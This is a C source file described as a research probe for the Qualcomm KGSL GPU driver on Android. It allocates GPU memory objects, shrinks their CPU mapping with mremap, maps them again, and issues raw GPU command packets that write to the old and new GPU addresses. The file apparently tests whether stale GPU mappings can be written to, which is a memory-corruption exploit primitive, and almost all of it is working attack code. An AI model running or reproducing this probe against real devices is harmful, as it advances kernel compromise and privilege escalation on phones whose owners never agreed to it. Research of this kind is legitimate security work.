/*
 * Baiji KGSL research probe.
 * Portions adapted from Gonvar/kgsl-1905-msm8953 (MIT).
 * Upstream portions remain MIT; baiji-specific work is MITNC-1.0.
 * See THIRD_PARTY_NOTICES.md and LICENSES/MIT-kgsl-1905-msm8953.txt.
 * SPDX-License-Identifier: MIT AND LicenseRef-MITNC-1.0
 * Rights-Reserved: TDM reserved under EU 2019/790 Art. 4(3), subject to LICENSE
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <unistd.h>

#define KGSL_IOC_TYPE 0x09
#define USE_CPU_MAP 0x10000000ULL
#define ESIZE 0x200000UL
struct kgsl_gpuobj_alloc { uint64_t size, flags, va_len, mmapsize; unsigned int id, metadata_len; uint64_t metadata; };
struct kgsl_gpuobj_info { uint64_t gpuaddr, flags, size, va_len, va_addr; unsigned int id; };
struct kgsl_gpumem_alloc_id { unsigned int id, flags; size_t size, mmapsize; unsigned long gpuaddr; };
struct kgsl_drawctxt_create { unsigned int flags, drawctxt_id; };
struct kgsl_device_waittimestamp_ctxtid { unsigned int context_id, timestamp, timeout; };
struct kgsl_command_object { uint64_t offset, gpuaddr, size; unsigned int flags, id; };
struct kgsl_gpu_command { uint64_t flags, cmdlist; unsigned int cmdsize, numcmds;
  uint64_t objlist; unsigned int objsize, numobjs; uint64_t synclist; unsigned int syncsize, numsyncs, context_id, timestamp; };
#define IOCTL_GPUOBJ_ALLOC _IOWR(KGSL_IOC_TYPE,0x45,struct kgsl_gpuobj_alloc)
#define IOCTL_GPUOBJ_INFO _IOWR(KGSL_IOC_TYPE,0x47,struct kgsl_gpuobj_info)
#define IOCTL_GPUMEM_ALLOC_ID _IOWR(KGSL_IOC_TYPE,0x34,struct kgsl_gpumem_alloc_id)
#define IOCTL_CTXT_CREATE _IOWR(KGSL_IOC_TYPE,0x13,struct kgsl_drawctxt_create)
#define IOCTL_GPU_COMMAND _IOWR(KGSL_IOC_TYPE,0x4A,struct kgsl_gpu_command)
#define IOCTL_WAITTS _IOW(KGSL_IOC_TYPE,0x7,struct kgsl_device_waittimestamp_ctxtid)
#define KGSL_CONTEXT_PREAMBLE 0x10
#define KGSL_CONTEXT_NO_GMEM_ALLOC 0x2
#define KGSL_CMDBATCH_MEMLIST 0x1
#define KGSL_CMDLIST_IB 0x1
#define KGSL_OBJLIST_MEMOBJ 0x8
#define T3(op,cnt) ((3u<<30)|(((cnt)-1u)<<16)|(((op)&0xffu)<<8))
#define CP_MEM_WRITE 0x3d
#define CP_EVENT_WRITE 0x46
#define CACHE_FLUSH_TS 4

static int fd;
static unsigned context;
static uint32_t *cmd;
static unsigned cmd_id;
static uint64_t cmd_gpu, mark_gpu;
static uint32_t *mark;

static int submit(uint32_t words) {
    struct kgsl_command_object object = {0};
    object.gpuaddr = cmd_gpu;
    object.size = (uint64_t)words * 4;
    object.flags = KGSL_CMDLIST_IB;
    struct kgsl_gpu_command gc = {0};
    gc.flags = KGSL_CMDBATCH_MEMLIST;
    gc.context_id = context;
    gc.cmdlist = (uint64_t)(uintptr_t)&object;
    gc.cmdsize = sizeof(object);
    gc.numcmds = 1;
    if (ioctl(fd, IOCTL_GPU_COMMAND, &gc) < 0)
        return -1;
    struct kgsl_device_waittimestamp_ctxtid wait = {context, gc.timestamp, 2000};
    return ioctl(fd, IOCTL_WAITTS, &wait);
}

static int gpu_write(uint32_t gpuaddr, uint32_t value) {
    uint32_t *p = cmd;
    memset(cmd, 0, 0x10000);
    memset(mark, 0, 0x1000);
    *p++ = T3(CP_MEM_WRITE, 2);
    *p++ = gpuaddr;
    *p++ = value;
    *p++ = T3(CP_EVENT_WRITE, 3);
    *p++ = CACHE_FLUSH_TS;
    *p++ = (uint32_t)mark_gpu;
    *p++ = 0x77;
    int rc = submit((uint32_t)(p - cmd));
    printf("gpu_write(%08x)=%08x rc=%d mark=%08x\n", gpuaddr, value, rc, mark[0]);
    return rc;
}

int main(void) {
    setvbuf(stdout, NULL, _IONBF, 0);
    fd = open("/dev/kgsl-3d0", O_RDWR);
    if (fd < 0)
        return 1;

    struct kgsl_gpumem_alloc_id c = {.size = 0x10000};
    if (ioctl(fd, IOCTL_GPUMEM_ALLOC_ID, &c) < 0)
        return 1;
    cmd_id = c.id;
    cmd_gpu = c.gpuaddr;
    cmd = mmap(NULL, 0x10000, PROT_READ | PROT_WRITE, MAP_SHARED, fd,
               (off_t)c.id << 12);
    struct kgsl_gpumem_alloc_id m = {.size = 0x1000};
    if (ioctl(fd, IOCTL_GPUMEM_ALLOC_ID, &m) < 0)
        return 1;
    mark_gpu = m.gpuaddr;
    mark = mmap(NULL, 0x1000, PROT_READ | PROT_WRITE, MAP_SHARED, fd,
                (off_t)m.id << 12);
    struct kgsl_drawctxt_create cc = {
        .flags = KGSL_CONTEXT_PREAMBLE | KGSL_CONTEXT_NO_GMEM_ALLOC
    };
    if (ioctl(fd, IOCTL_CTXT_CREATE, &cc) < 0)
        return 1;
    context = cc.drawctxt_id;

    struct kgsl_gpuobj_alloc a = {
        .size = ESIZE, .flags = USE_CPU_MAP, .va_len = ESIZE
    };
    if (ioctl(fd, IOCTL_GPUOBJ_ALLOC, &a) < 0)
        return 1;
    size_t maplen = (size_t)a.mmapsize;
    void *first = mmap(NULL, maplen, PROT_READ | PROT_WRITE, MAP_SHARED,
                       fd, (off_t)a.id << 12);
    if (first == MAP_FAILED)
        return 1;
    struct kgsl_gpuobj_info info = {.id = a.id};
    ioctl(fd, IOCTL_GPUOBJ_INFO, &info);
    uint32_t first_gpu = (uint32_t)info.gpuaddr;
    printf("first cpu=%p gpu=%08x maplen=%zx\n", first, first_gpu, maplen);

    void *small = mremap(first, maplen, 0x1000, 0);
    if (small == MAP_FAILED)
        return 1;
    memset(&info, 0, sizeof(info));
    info.id = a.id;
    ioctl(fd, IOCTL_GPUOBJ_INFO, &info);
    printf("after shrink gpu=%08x va=%08llx small=%p\n", (uint32_t)info.gpuaddr,
           (unsigned long long)info.va_addr, small);

    void *second = mmap(NULL, maplen, PROT_READ | PROT_WRITE, MAP_SHARED,
                        fd, (off_t)a.id << 12);
    if (second == MAP_FAILED) {
        printf("second mmap: %s\n", strerror(errno));
        return 1;
    }
    memset(&info, 0, sizeof(info));
    info.id = a.id;
    ioctl(fd, IOCTL_GPUOBJ_INFO, &info);
    uint32_t second_gpu = (uint32_t)info.gpuaddr;
    printf("second cpu=%p gpu=%08x\n", second, second_gpu);

    *(volatile uint32_t *)small = 0;
    *(volatile uint32_t *)second = 0;
    if (gpu_write(first_gpu, 0x13579bdf) == 0)
        printf("via first: small=%08x second=%08x\n",
               *(uint32_t *)small, *(uint32_t *)second);
    if (gpu_write(second_gpu, 0x2468ace0) == 0)
        printf("via second: small=%08x second=%08x\n",
               *(uint32_t *)small, *(uint32_t *)second);
    return 0;
}
